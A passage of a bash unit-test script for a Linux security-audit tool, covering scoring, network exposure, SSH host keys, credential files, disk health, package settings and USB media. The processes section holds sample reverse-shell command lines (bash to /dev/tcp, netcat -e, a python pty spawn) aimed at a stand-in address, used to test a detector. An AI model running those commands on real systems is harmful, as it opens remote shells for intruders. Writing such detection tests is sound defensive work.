#!/usr/bin/env bash
# Unit tests for the audit's pure functions. No root needed, nothing on the system is changed.
# Usage: bash tests/run-tests.sh        (exit code 0 = all tests passed)

set -u
TESTS_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
AUDIT_ROOT="$(dirname "$TESTS_DIR")"
AUDIT_ENTRY="${AUDIT_ROOT}/system-audit.sh"
AUDIT_LIB="${AUDIT_ROOT}/system-audit/lib"
for module in "$AUDIT_LIB"/*.sh "$AUDIT_ROOT"/system-audit/checks/*.sh; do
    # shellcheck source=/dev/null
    source "$module"
done
set +o pipefail

TMP_DIR=$(mktemp -d)
trap 'rm -rf -- "$TMP_DIR"' EXIT
FAILED=0
PASSED=0

assert_eq() {   # assert_eq NAME EXPECTED ACTUAL
    if [[ "$2" == "$3" ]]; then
        PASSED=$((PASSED + 1))
    else
        FAILED=$((FAILED + 1))
        printf 'FAIL %s\n  expected: %q\n  actual:   %q\n' "$1" "$2" "$3"
    fi
}
assert_true()  { if "${@:2}"; then PASSED=$((PASSED + 1)); else FAILED=$((FAILED + 1)); echo "FAIL $1 (expected true)"; fi; }
assert_false() { if "${@:2}"; then FAILED=$((FAILED + 1)); echo "FAIL $1 (expected false)"; else PASSED=$((PASSED + 1)); fi; }

# --- formatting and scoring ------------------------------------------------------------
assert_eq "format_duration seconds" "42s" "$(format_duration 42)"
assert_eq "format_duration minutes" "8m 24s" "$(format_duration 504)"
CRITICAL_COUNT=0 WARNING_COUNT=8
assert_eq "score with 8 warnings" "92" "$(security_score)"
CRITICAL_COUNT=1 WARNING_COUNT=40
assert_eq "warnings are capped at 25" "63" "$(security_score)"
CRITICAL_COUNT=9 WARNING_COUNT=0
assert_eq "score never below 0" "0" "$(security_score)"
assert_eq "grade A" "A" "$(score_grade 92)"
assert_eq "grade C" "C" "$(score_grade 70)"
assert_eq "grade F" "F" "$(score_grade 10)"
assert_true  "mode 755 has group/other write? no -> other exec" mode_has 755 001
assert_false "mode 755 has no group/other write" mode_has 755 022
assert_true  "mode 777 is world-writable" mode_has 777 002
assert_eq "md_escape replaces backticks" "a 'b' c" "$(md_escape 'a `b` c')"
assert_eq "plural one" "1 note" "$(plural 1 note)"
assert_eq "plural many" "0 warnings" "$(plural 0 warning)"
assert_eq "repeat_glyph" "===" "$(repeat_glyph = 3)"

# --- findings: --fix option and counters -------------------------------------------------
PASSED_COUNT=0 WARNING_COUNT=0 CRITICAL_COUNT=0 INFO_COUNT=0 TOTAL_CHECKS=0
FINDING_SEV=() FINDING_MSG=() FINDING_FIX=() FINDING_DETAILS=() FINDING_SECTION=() FINDING_SHORT=()
log_pass "fine" > /dev/null
log_warn --fix "chmod 700 /x" "loose folder" "/x (mode 755)" > /dev/null
log_info "a note" > /dev/null
assert_eq "pass and warn are checks, info is not" "2" "$TOTAL_CHECKS"
assert_eq "warn recorded" "warn" "${FINDING_SEV[0]}"
assert_eq "fix recorded" "chmod 700 /x" "${FINDING_FIX[0]}"
assert_eq "message without the option" "loose folder" "${FINDING_MSG[0]}"
assert_eq "detail recorded" "/x (mode 755)" "${FINDING_DETAILS[0]}"
assert_eq "info has no fix" "" "${FINDING_FIX[1]}"

# --- network ---------------------------------------------------------------------------
assert_eq "localhost scope" "Localhost" "$(socket_scope 127.0.0.53%lo 53 "" "")"
assert_eq "ipv6 loopback" "Localhost" "$(socket_scope '[::1]' 631 "" "")"
assert_eq "multicast is not public" "Multicast" "$(socket_scope 224.0.0.251 5353 "" "")"
assert_eq "ipv6 multicast" "Multicast" "$(socket_scope '[ff02::fb]' 5353 "" "")"
assert_eq "dhcp client is link-local" "Link-local" "$(socket_scope '[fe80::1]%wlp1s0' 546 "" "")"
assert_eq "bridge by interface" "VM-bridge" "$(socket_scope 0.0.0.0%virbr0 67 virbr0 "")"
assert_eq "bridge by address" "VM-bridge" "$(socket_scope 192.168.122.1 53 virbr0 192.168.122.1)"
assert_eq "wildcard is public" "Public" "$(socket_scope 0.0.0.0 5353 virbr0 192.168.122.1)"

UFW_RULESET='table ip filter {
	chain INPUT {
		type filter hook input priority filter; policy drop;
		counter packets 0 bytes 0 jump ufw-before-input
	}
}'
DOCKER_RULESET='table ip nat {
	chain POSTROUTING {
		type nat hook postrouting priority srcnat; policy accept;
		oifname != "docker0" ip saddr 172.17.0.0/16 masquerade
	}
}
table ip filter {
	chain FORWARD {
		type filter hook forward priority filter; policy drop;
		counter drop
	}
}'
RULES_RULESET='table inet fw {
	chain in {
		type filter hook input priority 0; policy accept;
		ct state established accept
		tcp dport 22 reject
	}
}'
assert_true  "ufw-style input chain filters" nft_filters_input "$UFW_RULESET"
assert_false "docker tables do not filter input" nft_filters_input "$DOCKER_RULESET"
assert_true  "reject rule in an input chain filters" nft_filters_input "$RULES_RULESET"

ip() { printf '%s\n' \
    "1: lo: <LOOPBACK,UP> mtu 65536 \\    link/loopback 00:00 promiscuity 0 allmulti 0" \
    "9: veth12ab@if8: <BROADCAST> mtu 1500 \\    link/ether aa promiscuity 1" \
    "3: wlp1s0: <BROADCAST,UP> \\    link/ether bb promiscuity 2"; }
assert_eq "promiscuity counter parsed" "veth12ab capture,wlp1s0 capture" "$(promisc_interfaces | paste -sd, -)"
unset -f ip

PORTS=$'web\t0.0.0.0:8080->80/tcp, [::]:8080->80/tcp\nlocal\t127.0.0.1:8072->8072/tcp\nnone\t5301/tcp'
assert_eq "docker ports on all interfaces" $'web: 0.0.0.0:8080->80/tcp\nweb: [::]:8080->80/tcp' "$(docker_exposed_ports "$PORTS")"
assert_eq "loopback-only ports are fine" "" "$(docker_exposed_ports $'local\t127.0.0.1:8072->8072/tcp')"

# --- processes -------------------------------------------------------------------------
rs() { grep -Eq "$REVERSE_SHELL_RE" <<< "$1"; }
assert_true  "bash to /dev/tcp" rs "artem 1 bash -c bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"
assert_true  "netcat -e" rs "root 2 nc -e /bin/sh 10.0.0.1 4444"
assert_true  "python pty" rs "root 3 python3 -c import pty,socket;pty.spawn('/bin/sh')"
assert_false "ssh with a key file" rs "artem 4 ssh -i /home/artem/.ssh/id_ed25519 host"
assert_false "interactive zsh" rs "artem 5 /usr/bin/zsh -i"
assert_false "plain bash -i" rs "artem 6 bash -i"

# --- persistence ---------------------------------------------------------------------
assert_eq "program of a plain exec line" "/usr/bin/foo" "$(unit_program "/usr/bin/foo --bar")"
assert_eq "script run by an interpreter" "/home/u/x.py" "$(unit_program "/usr/bin/python3 /home/u/x.py arg")"
assert_eq "interpreter with an option" "/usr/bin/python3" "$(unit_program "/usr/bin/python3 -m http.server")"

# --- mounts and kernels ----------------------------------------------------------------
assert_true  "/media is external" is_external_mount /media/artem/SD-512
assert_true  "/run/media is external" is_external_mount /run/media/user/disk
assert_false "/home is not external" is_external_mount /home
assert_false "/mediaserver is not external" is_external_mount /mediaserver

# --- comparison with the previous run ----------------------------------------------------
REPORT_DIR="$TMP_DIR/reports"
mkdir -p "$REPORT_DIR"
cat > "$REPORT_DIR/audit-2026-01-01_10-00-00.findings" <<'FINDINGS'
#	version=5.0	quick=false	interrupted=false	score=90
S	Network
S	Files
F	warn	Network	avahi is listening
F	warn	Files	Old warning that will be fixed
F	warn	Files	Filesystems at least 80% full:
D	warn	Files	Filesystems at least 80% full:	/data: 85% used
F	crit	Network	Ports open:
D	crit	Network	Ports open:	tcp 22
FINDINGS
FINDINGS_FILE="$REPORT_DIR/audit-2026-01-02_10-00-00.findings"
cat > "$FINDINGS_FILE" <<'FINDINGS'
#	version=5.0	quick=false	interrupted=false	score=80
S	Network
S	Files
F	warn	Network	avahi is listening
F	warn	Network	A brand new warning
F	warn	Files	Filesystems at least 80% full:
D	warn	Files	Filesystems at least 80% full:	/data: 91% used
F	crit	Network	Ports open:
D	crit	Network	Ports open:	tcp 22
D	crit	Network	Ports open:	tcp 23
FINDINGS
QUICK_MODE=false SECTION_TOTAL=2 CRITICAL_COUNT=0 WARNING_COUNT=0
compare_with_previous
assert_eq "previous run label" "2026-01-01 10:00" "$PREV_LABEL"
assert_eq "previous score" "90" "$PREV_SCORE"
assert_eq "one new finding" "1" "$(change_count NEW)"
assert_eq "one finding with a new item" "1" "$(change_count ITEM)"
assert_eq "one resolved finding" "1" "$(change_count GONE)"
assert_true "numbers alone are no change" bash -c '! grep -q "91%" <<< "$1"' _ "$CHANGES"
assert_true "new item is tcp 23" matches $'ITEM\tcrit\tNetwork\tPorts open:\ttcp 23' "$CHANGES"

# An interrupted or quick run is never the baseline of a full run
sed -i 's/interrupted=false/interrupted=true/' "$REPORT_DIR/audit-2026-01-01_10-00-00.findings"
PREV_LABEL="" CHANGES=""
compare_with_previous
assert_eq "interrupted run is skipped" "" "$PREV_LABEL"

# --- SSH client: history parsing, key comparison, config risks ---------------------------
cat > "$TMP_DIR/history" <<'HIST'
: 1700000000:0;ssh -p 2222 -i ~/.ssh/id_ed25519 admin@vps.example.com
ssh user@10.0.0.5 'uptime'
ssh-keygen -F github.com
scp -P 2200 file.txt deploy@build.example.org:/tmp/
git remote add up ssh://git@git.example.net:7999/team/app.git
git clone git@github.com:org/repo.git
echo http://example.com:8080/x
HIST
assert_eq "history targets" $'10.0.0.5 22\nbuild.example.org 2200\ngit.example.net 7999\ngithub.com 22\nvps.example.com 2222' \
    "$(ssh_history_targets "$TMP_DIR/history")"
assert_eq "keys match" "match" "$(compare_host_keys $'ssh-ed25519 AAA\nssh-rsa BBB' $'ssh-ed25519 AAA\necdsa CCC')"
assert_eq "key changed" "changed ssh-ed25519" "$(compare_host_keys 'ssh-ed25519 OLD' 'ssh-ed25519 NEW')"
assert_eq "old key still trusted" "stale ssh-rsa" "$(compare_host_keys $'ssh-rsa OLD\nssh-rsa NEW' 'ssh-rsa NEW')"
assert_eq "no common key type" "nocommon" "$(compare_host_keys 'ssh-dss X' 'ssh-ed25519 Y')"
assert_eq "known host name, default port" "host" "$(known_host_name host 22)"
assert_eq "known host name, other port" "[host]:2222" "$(known_host_name host 2222)"
printf 'Host *\n  ForwardAgent yes\nHost vm1\n  StrictHostKeyChecking=no\n  UserKnownHostsFile /dev/null\nHost web\n  ForwardAgent no\n' > "$TMP_DIR/ssh_config"
assert_eq "ssh config risks" $'2|1|Host *|ForwardAgent yes\n4|0|Host vm1|StrictHostKeyChecking no\n5|0|Host vm1|UserKnownHostsFile /dev/null' \
    "$(ssh_config_risks "$TMP_DIR/ssh_config")"

# End to end: a hashed known_hosts entry whose host now presents another key. A stand-in
# ssh-keyscan on PATH answers instead of the network.
if have ssh-keygen; then
    mkdir -p "$TMP_DIR/home/.ssh" "$TMP_DIR/bin"
    ssh-keygen -q -t ed25519 -N '' -f "$TMP_DIR/old" && ssh-keygen -q -t ed25519 -N '' -f "$TMP_DIR/new"
    echo "test.example $(cut -d' ' -f1,2 "$TMP_DIR/old.pub")" > "$TMP_DIR/home/.ssh/known_hosts"
    ssh-keygen -q -H -f "$TMP_DIR/home/.ssh/known_hosts" > /dev/null 2>&1
    echo "ssh test.example" > "$TMP_DIR/home/.bash_history"
    printf '#!/bin/sh\necho "test.example %s"\n' "$(cut -d' ' -f1,2 "$TMP_DIR/new.pub")" > "$TMP_DIR/bin/ssh-keyscan"
    chmod +x "$TMP_DIR/bin/ssh-keyscan"
    human_accounts() { echo "tester:1000:$TMP_DIR/home:/bin/bash"; }
    WORK_DIR="$TMP_DIR" OFFLINE_MODE=false WELL_KNOWN_SSH_HOSTS=()
    FINDING_SEV=() FINDING_MSG=() FINDING_DETAILS=()
    PATH="$TMP_DIR/bin:$PATH" audit_known_host_keys > "$TMP_DIR/known.out"
    assert_eq "changed host key is a warning" "warn" "${FINDING_SEV[0]:-none}"
    assert_true "warning names the host" matches 'test\.example:22' "${FINDING_DETAILS[0]:-}"
    # Same key again: the host matches
    printf '#!/bin/sh\necho "test.example %s"\n' "$(cut -d' ' -f1,2 "$TMP_DIR/old.pub")" > "$TMP_DIR/bin/ssh-keyscan"
    FINDING_SEV=() FINDING_MSG=()
    PATH="$TMP_DIR/bin:$PATH" audit_known_host_keys > "$TMP_DIR/known.out"
    assert_eq "unchanged host key passes" "pass" "${FINDING_SEV[0]:-pass}"
    assert_true "pass line names the host" matches 'match what 1 host' "$(cat "$TMP_DIR/known.out")"
    unset -f human_accounts
    # shellcheck source=/dev/null
    source "$AUDIT_LIB/30-helpers.sh"
fi

# --- stored credentials ----------------------------------------------------------------
mkdir -p "$TMP_DIR/cred/.docker" "$TMP_DIR/cred/.aws"
echo 'https://user:ghp_secret@github.com' > "$TMP_DIR/cred/.git-credentials"; chmod 644 "$TMP_DIR/cred/.git-credentials"
echo '{"auths": {"r.example": {"auth": "dXNlcjpwYXNz"}}}' > "$TMP_DIR/cred/.docker/config.json"; chmod 600 "$TMP_DIR/cred/.docker/config.json"
echo '{"credsStore": "secretservice", "auths": {"r.example": {}}}' > "$TMP_DIR/cred/.docker/config.json.bak"
printf '[default]\naws_access_key_id = X\n' > "$TMP_DIR/cred/.aws/credentials"
assert_eq "credential files found" \
    "$TMP_DIR/cred/.git-credentials|Git credential store (credential.helper store)|644|1
$TMP_DIR/cred/.docker/config.json|Docker registry logins|600|1" "$(credential_hits "$TMP_DIR/cred")"

# --- hardware health -------------------------------------------------------------------
NVME_OK='SMART overall-health self-assessment test result: PASSED
Critical Warning:                   0x00
Available Spare:                    100%
Available Spare Threshold:          10%
Percentage Used:                    3%
Power On Hours:                     4,512
Media and Data Integrity Errors:    0'
NVME_BAD='SMART overall-health self-assessment test result: FAILED!
Critical Warning:                   0x04
Available Spare:                    5%
Available Spare Threshold:          10%
Percentage Used:                    97%
Media and Data Integrity Errors:    12'
ATA_BAD='SMART overall-health self-assessment test result: PASSED
ID# ATTRIBUTE_NAME          FLAG     VALUE WORST THRESH TYPE      UPDATED  WHEN_FAILED RAW_VALUE
  5 Reallocated_Sector_Ct   0x0033   090   090   010    Pre-fail  Always       -       24
  9 Power_On_Hours          0x0032   080   080   000    Old_age   Always       -       17000
197 Current_Pending_Sector  0x0012   100   100   000    Old_age   Always       -       0'
assert_eq "healthy NVMe" "" "$(smart_problems "$NVME_OK")"
assert_eq "NVMe summary" "PASSED, 3% used, 4512 h" "$(smart_summary "$NVME_OK")"
assert_eq "failing NVMe" "5" "$(smart_problems "$NVME_BAD" | wc -l)"
assert_eq "reallocated sectors" "24 Reallocated_Sector_Ct" "$(smart_problems "$ATA_BAD")"
assert_eq "ATA summary" "PASSED, 17000 h" "$(smart_summary "$ATA_BAD")"
KLOG='Dec 10 kernel: MCE: In-kernel MCE decoding enabled.
Dec 10 kernel: blk_update_request: I/O error, dev mmcblk0, sector 123
Dec 10 kernel: Buffer I/O error on dev mmcblk0p1, logical block 9
Dec 11 kernel: EXT4-fs error (device dm-1): ext4_find_entry:1455: inode #2: comm ls: reading directory lblock 0
Dec 11 kernel: I/O error, dev loop3, sector 5
Dec 11 kernel: mce: [Hardware Error]: Machine check events logged'
assert_eq "storage errors grouped by device" $'cpu/memory (machine check)\t1\ndm-1\t1\nmmcblk0\t2' \
    "$(storage_error_summary "$KLOG" | cut -f1,2)"

# --- APT trust, containers, Wi-Fi profiles -------------------------------------------------
cat > "$TMP_DIR/a.sources" <<'SRC'
Types: deb
URIs: http://deb.example.org/debian/
Suites: trixie-backports
Signed-By:

Types: deb
URIs: https://vendor.example/apt
Signed-By:
 -----BEGIN PGP PUBLIC KEY BLOCK-----
 abc
 -----END PGP PUBLIC KEY BLOCK-----

Types: deb
URIs: https://off.example/apt
Enabled: no
SRC
assert_eq "deb822 signed-by detection" "http://deb.example.org/debian/|no|$TMP_DIR/a.sources
https://vendor.example/apt|yes|$TMP_DIR/a.sources" "$(apt_repo_entries "$TMP_DIR/a.sources")"
INSPECT='/web|false|bridge|/home/u/site |private|[]
/agent|false|host|/ |host|[SYS_ADMIN NET_ADMIN]
/ok|false|bridge|/srv/data |private|<no value>'
assert_eq "container escapes" $'agent: shares the host PID namespace (sees and can signal every host process)\nagent: added capabilities [SYS_ADMIN NET_ADMIN]\nagent: host path / is mounted' \
    "$(container_escapes "$INSPECT")"
printf '[connection]\nid=Cafe\ntype=wifi\n[wifi]\nssid=Cafe Free\n[ipv4]\nmethod=auto\n' > "$TMP_DIR/open.nmconnection"
printf '[connection]\nid=Home\ntype=wifi\n[wifi]\nssid=Home\n[wifi-security]\nkey-mgmt=wpa-psk\n' > "$TMP_DIR/home.nmconnection"
printf '[connection]\nid=Hotel\ntype=wifi\nautoconnect=false\n[wifi]\nssid=Hotel\n' > "$TMP_DIR/manual.nmconnection"
assert_eq "open auto-connect profile" "Cafe Free" "$(nm_open_autoconnect "$TMP_DIR/open.nmconnection")"
assert_false "WPA profile is not open" nm_open_autoconnect "$TMP_DIR/home.nmconnection"
assert_false "manual open profile is fine" nm_open_autoconnect "$TMP_DIR/manual.nmconnection"

# --- Pre-flight tool registry ------------------------------------------------------------
bad_entries=""
for entry in "${AUDIT_TOOLS[@]}"; do
    IFS='|' read -r t_tool _ _ t_kind t_purpose <<< "$entry"
    [[ "$(tr -cd '|' <<< "$entry")" == "||||" && -n "$t_tool" && -n "$t_purpose" \
       && "$t_kind" =~ ^(base|scan|context|loadtest)$ ]] || bad_entries+="${entry}; "
done
assert_eq "tool registry entries are well-formed" "" "$bad_entries"
SAVED_TOOLS=("${AUDIT_TOOLS[@]}")
SAVED_PKG_MGR=$PKG_MGR
AUDIT_TOOLS=(
    "bash|bash|bash|base|shell"
    "no-such-scanner-x|scan-pkg|scan-rpm|scan|a scanner"
    "no-such-scanner-y|scan-pkg|scan-rpm|scan|same package"
    "no-such-tool-z|ctx-pkg|ctx-rpm|context|only when used"
    "no-such-dnf-tool|-|dnf-only|base|other family"
)
PKG_MGR=apt
preflight_scan
assert_eq "preflight counts (other family skipped)" "1/4" "${PREFLIGHT_FOUND}/${PREFLIGHT_TOTAL}"
assert_eq "preflight offers each package once" "scan-pkg" "${PREFLIGHT_INSTALL[*]}"
assert_eq "preflight missing scanners" "no-such-scanner-x|scan-pkg|a scanner no-such-scanner-y|scan-pkg|same package" "${PREFLIGHT_MISSING_SCAN[*]}"
assert_eq "preflight optional tools" "no-such-tool-z" "${PREFLIGHT_OPTIONAL[*]}"
assert_eq "missing tool is not available" "0" "${TOOL_FOUND[no-such-scanner-x]}"
AUDIT_TOOLS=("${SAVED_TOOLS[@]}")
PKG_MGR=$SAVED_PKG_MGR
TOOL_FOUND=()
assert_eq "install hint (apt)" "apt install --no-install-recommends debsecan lynis" "$(PKG_MGR=apt pkg_install_hint debsecan lynis)"
SAVED_TTY=$STDOUT_IS_TTY
STDOUT_IS_TTY=false
assert_false "no install question without a terminal" ask_yes_no "Install?"
STDOUT_IS_TTY=$SAVED_TTY

# --- Miner processes ----------------------------------------------------------------------
fake_proc() {   # fake_proc PID BINARY ARG...: a /proc/PID entry with an exe link and a cmdline
    local pid=$1 bin=$2
    shift 2
    mkdir -p "$TMP_DIR/proc/$pid"
    [[ -n "$bin" ]] && ln -s "$bin" "$TMP_DIR/proc/$pid/exe"
    if [[ $# -gt 0 ]]; then printf '%s\0' "$@" > "$TMP_DIR/proc/$pid/cmdline"; else : > "$TMP_DIR/proc/$pid/cmdline"; fi
}
fake_proc 101 /home/u/.local/share/claude/versions/2.1 claude --name sysupdate
fake_proc 102 "/tmp/.x/sysupdate (deleted)" sysupdate
fake_proc 103 /usr/bin/zsh zsh /home/u/bin/sysupdate
fake_proc 104 /opt/x/kthreadd2 kthreadd2 -o stratum+tcp://pool.example:3333
fake_proc 105 ""
assert_eq "miner processes by binary and pool argument" "$(id -un) 102 /tmp/.x/sysupdate [sysupdate]
$(id -un) 104 /opt/x/kthreadd2 [kthreadd2 -o stratum+tcp://pool.example:3333]" "$(miner_processes "$TMP_DIR/proc")"

# --- Key and password age ----------------------------------------------------------------
touch -d '2024-01-10 12:00' "$TMP_DIR/id_test.pub"
touch -d '2026-03-01 12:00' "$TMP_DIR/id_test"
assert_eq "key age uses the older .pub time" "$(date -d '2024-01-10 12:00' +%s)" "$(key_created_epoch "$TMP_DIR/id_test")"
touch -d '2025-05-05 12:00' "$TMP_DIR/id_nopub"
assert_eq "key age without .pub" "$(date -d '2025-05-05 12:00' +%s)" "$(key_created_epoch "$TMP_DIR/id_nopub")"
SHADOW_SAMPLE='root:$y$j9T$abc:20000:0:99999:7:::
alice:$y$j9T$def:20400:0:99999:7:::
locked:!$y$j9T$ghi:19000:0:99999:7:::
forced:$y$j9T$jkl:0:0:99999:7:::
noaging:$y$j9T$mno::0:99999:7:::'
assert_eq "password ages" "root|2024-10-04|437" "$(password_ages "$SHADOW_SAMPLE" 20437 365)"

# --- Known vulnerabilities ----------------------------------------------------------------
mkdir -p "$TMP_DIR/vulns"
printf 'Not affected\n' > "$TMP_DIR/vulns/meltdown"
printf 'Vulnerable: Clear CPU buffers attempted, no microcode\n' > "$TMP_DIR/vulns/tsa"
printf 'Mitigation: Retpolines; STIBP: always-on; BHI: Vulnerable\n' > "$TMP_DIR/vulns/spectre_v2"
printf 'Mitigation: Clear CPU buffers; SMT vulnerable\n' > "$TMP_DIR/vulns/mds"
printf 'Mitigation: PTE Inversion\n' > "$TMP_DIR/vulns/l1tf"
printf 'Unknown: Dependent on hypervisor status\n' > "$TMP_DIR/vulns/future_flaw"
assert_eq "CPU flaw states" "future_flaw|unknown|Unknown: Dependent on hypervisor status
l1tf|mitigated|Mitigation: PTE Inversion
mds|partial|Mitigation: Clear CPU buffers; SMT vulnerable
meltdown|unaffected|Not affected
spectre_v2|partial|Mitigation: Retpolines; STIBP: always-on; BHI: Vulnerable
tsa|vulnerable|Vulnerable: Clear CPU buffers attempted, no microcode" "$(cpu_flaw_states "$TMP_DIR/vulns")"
assert_eq "CPU flaw label" "Transient Scheduler Attacks (CVE-2024-36350, CVE-2024-36357)" "$(cpu_flaw_label tsa)"
assert_eq "unknown CPU flaw label" "future_flaw" "$(cpu_flaw_label future_flaw)"
UNCHECKED=$(cpu_flaws_unchecked "$TMP_DIR/vulns")
assert_eq "flaws an old kernel does not know" "12" "$(count_lines "$UNCHECKED")"
assert_true "VMScape reported as unchecked" matches '^VMScape \(CVE-2025-40300\)$' "$UNCHECKED"
assert_false "known flaw is not unchecked" matches '^Transient Scheduler' "$UNCHECKED"
DEBSECAN_OUT='CVE-2026-0001 libfreerdp3-3
CVE-2026-0001 libwinpr3-3
CVE-2026-0002 linux-libc-dev (low urgency)
CVE-2026-0003 libssl3t64 (fixed)
CVE-2026-0004 libssl3t64 (fixed, remotely exploitable, high urgency)
CVE-2026-0005 openssh-client (remotely exploitable, high urgency)
TEMP-0000000-ABCDEF unknown-binary'
DEBSECAN_MAP=$'libfreerdp3-3\tfreerdp3\nlibwinpr3-3\tfreerdp3\nlinux-libc-dev\tlinux\nlibssl3t64\topenssl\nopenssh-client\topenssh'
assert_eq "debsecan digest" "fixed|openssl|2|CVE-2026-0003 CVE-2026-0004
open|freerdp3|1
open|linux|1
open|openssh|1
open|unknown-binary|1
total|4|2
urgent|CVE-2026-0005|openssh" "$(debsecan_digest "$DEBSECAN_OUT" "$DEBSECAN_MAP" | LC_ALL=C sort)"

# --- Package settings --------------------------------------------------------------------
UU_DUMP='Unattended-Upgrade::Origins-Pattern "";
Unattended-Upgrade::Origins-Pattern:: "origin=Debian,codename=${distro_codename},label=Debian";
Unattended-Upgrade::Origins-Pattern:: "origin=Debian,codename=${distro_codename}-security,label=Debian-Security";
Unattended-Upgrade::Allowed-Origins:: "${distro_id}:${distro_codename}-updates";'
assert_eq "unattended-upgrades patterns" "origin=Debian,codename=trixie,label=Debian
origin=Debian,codename=trixie-security,label=Debian-Security
o=Debian,a=trixie-updates
o=Debian,n=trixie-updates" "$(uu_patterns Debian trixie <<< "$UU_DUMP")"
UU_INDEXES='deb.debian.org|Debian|Debian|stable|trixie||main|/l/a_Packages
deb.debian.org|Debian|Debian|stable-updates|trixie-updates||main|/l/b_Packages
deb.debian.org|Debian Backports|Debian Backports|stable-backports|trixie-backports|yes|main|/l/c_Packages
dl.google.com|Google LLC|Google|stable|stable||main|/l/d_Packages'
assert_eq "repositories outside automatic updates" "deb.debian.org|Debian Backports|Debian Backports|stable-backports|trixie-backports|yes|main|/l/c_Packages
dl.google.com|Google LLC|Google|stable|stable||main|/l/d_Packages" \
    "$(uu_uncovered "$(uu_patterns Debian trixie <<< "$UU_DUMP")" "$UU_INDEXES")"
assert_eq "wildcard origin pattern" "" "$(uu_uncovered 'origin=Google*' 'dl.google.com|Google LLC|Google|stable|stable||main|/x')"
PKGS_SAMPLE=$'Package: firmware-realtek\nVersion: 2.0\n\nPackage: tzdata\nVersion: 2026b-1\n\nPackage: vim\nVersion: 9.9'
INSTALLED_SAMPLE=$'firmware-realtek\t2.0\ntzdata\t2026a-1\ncurl\t8.0'
assert_eq "packages from a normal repository" $'firmware-realtek\ntzdata' "$(installed_from_index "$INSTALLED_SAMPLE" "" <<< "$PKGS_SAMPLE")"
assert_eq "packages installed from backports" "firmware-realtek" "$(installed_from_index "$INSTALLED_SAMPLE" yes <<< "$PKGS_SAMPLE")"
assert_eq "pattern without codename" '"origin=Docker,suite=trixie";' "$(uu_pattern_for Docker trixie '')"
printf 'root_crypt UUID=1 none luks,discard\nhome_crypt UUID=2 none luks\n# x\n' > "$TMP_DIR/crypttab"
assert_eq "crypttab without discard" "home_crypt" "$(crypttab_without_discard "$TMP_DIR/crypttab")"
printf 'Listen localhost:631\nListen /run/cups/cups.sock\nPort 631\nListen 192.168.1.5:631\n' > "$TMP_DIR/cupsd.conf"
assert_eq "CUPS network listeners" $'Port 631\nListen 192.168.1.5:631' "$(cups_network_listeners "$TMP_DIR/cupsd.conf")"
if command -v python3 > /dev/null; then
    assert_eq "docker defaults without daemon.json" "json-file||false|false" "$(docker_daemon_settings "$TMP_DIR/none.json")"
    printf '{"log-driver": "local", "live-restore": true}' > "$TMP_DIR/daemon.json"
    assert_eq "docker daemon.json" "local||false|true" "$(docker_daemon_settings "$TMP_DIR/daemon.json")"
    printf '{"log-opts": {' > "$TMP_DIR/bad.json"
    assert_eq "invalid daemon.json" "ERROR" "$(docker_daemon_settings "$TMP_DIR/bad.json")"
fi
SAVED_MODULE_FN=$(declare -f module_available)
module_available() { [[ "$1" != rds ]]; }
assert_eq "rare protocol modules" $'sctp\ntipc' "$(rare_modules_enabled $'install dccp /bin/false\nblacklist  sctp_diag')"
eval "$SAVED_MODULE_FN"

# --- Ports & media ---------------------------------------------------------------------------
assert_eq "USB keyboard interface" "keyboard" "$(usb_interface_kind 03 01 01)"
assert_eq "USB storage interface" "storage" "$(usb_interface_kind 08 06 50)"
assert_eq "USB name without repeated maker" "CHERRY Wireless Device" "$(usb_name CHERRY 'CHERRY Wireless Device')"
fake_usb() {   # fake_usb DEV VID PID MAKER PRODUCT REMOVABLE IFACE:CLASS:SUB:PROTO...
    local name=$1 d="$TMP_DIR/usb/$1" i
    mkdir -p "$d"
    printf '%s\n' "$2" > "$d/idVendor"; printf '%s\n' "$3" > "$d/idProduct"
    printf '%s\n' "$4" > "$d/manufacturer"; printf '%s\n' "$5" > "$d/product"
    printf '480\n' > "$d/speed"; printf '%s\n' "$6" > "$d/removable"
    shift 6
    for i in "$@"; do
        IFS=: read -r n c sc pr <<< "$i"
        mkdir -p "$d/$name:$n"
        printf '%s\n' "$c" > "$d/$name:$n/bInterfaceClass"; printf '%s\n' "$sc" > "$d/$name:$n/bInterfaceSubClass"
        printf '%s\n' "$pr" > "$d/$name:$n/bInterfaceProtocol"
    done
}
fake_usb 3-1 abcd 1234 Evil "Flash Drive" removable 1.0:08:06:50 1.1:03:01:01
fake_usb 1-3 13d3 56fb Azurewave "Integrated Camera" fixed 1.0:0e:01:00
mkdir -p "$TMP_DIR/usb/usb1"
assert_eq "USB device list" "1-3|13d3:56fb|Azurewave Integrated Camera|480|fixed|camera|
3-1|abcd:1234|Evil Flash Drive|480|removable|storage,keyboard|" "$(usb_devices "$TMP_DIR/usb")"
USB_LOG='2026-12-12T10:00:00+01:00 a16 kernel: usb 3-1: New USB device found, idVendor=0781, idProduct=55ae, bcdDevice= 1.00
2026-12-12T10:00:00+01:00 a16 kernel: usb 3-1: Product: SanDisk Extreme
2026-12-12T10:00:00+01:00 a16 kernel: usb 3-1: Manufacturer: SanDisk
2026-12-13T09:00:00+01:00 a16 kernel: usb 3-1: New USB device found, idVendor=0781, idProduct=55ae, bcdDevice= 1.00
2026-12-13T09:00:01+01:00 a16 kernel: usb 3-2: New USB device found, idVendor=046a, idProduct=c131, bcdDevice= 1.01'
assert_eq "USB history" "0781:55ae|SanDisk Extreme|2026-12-13|2
046a:c131||2026-12-13|1" "$(usb_history <<< "$USB_LOG")"
mkdir -p "$TMP_DIR/media/Docs" "$TMP_DIR/media/Drivers" "$TMP_DIR/media/tools"
touch "$TMP_DIR/media/autorun.inf" "$TMP_DIR/media/Docs.lnk" "$TMP_DIR/media/Docs/report.pdf.exe" \
      "$TMP_DIR/media/Drivers/setup.exe" "$TMP_DIR/media/tools/run.sh" "$TMP_DIR/media/photo.jpg"
MEDIA_OUT=$(media_findings "$TMP_DIR/media" | LC_ALL=C sort)
assert_eq "risky files on media" "autorun|autorun.inf
disguised|Docs/report.pdf.exe
program|Drivers/setup.exe
script|tools/run.sh
shortcut|Docs.lnk" "$MEDIA_OUT"
assert_eq "media summary" $'1 program(s) in Drivers\n1 script(s) in tools' "$(media_summary "$MEDIA_OUT")"

# --- Logs --------------------------------------------------------------------------------------
JOURNAL_SAMPLE='-- Boot abc --
Dec 15 19:41:59 a16 su[1524]: pam_wtmpdb(su:session): add_entry: Adding an entry did not return SQLITE_DONE: 8
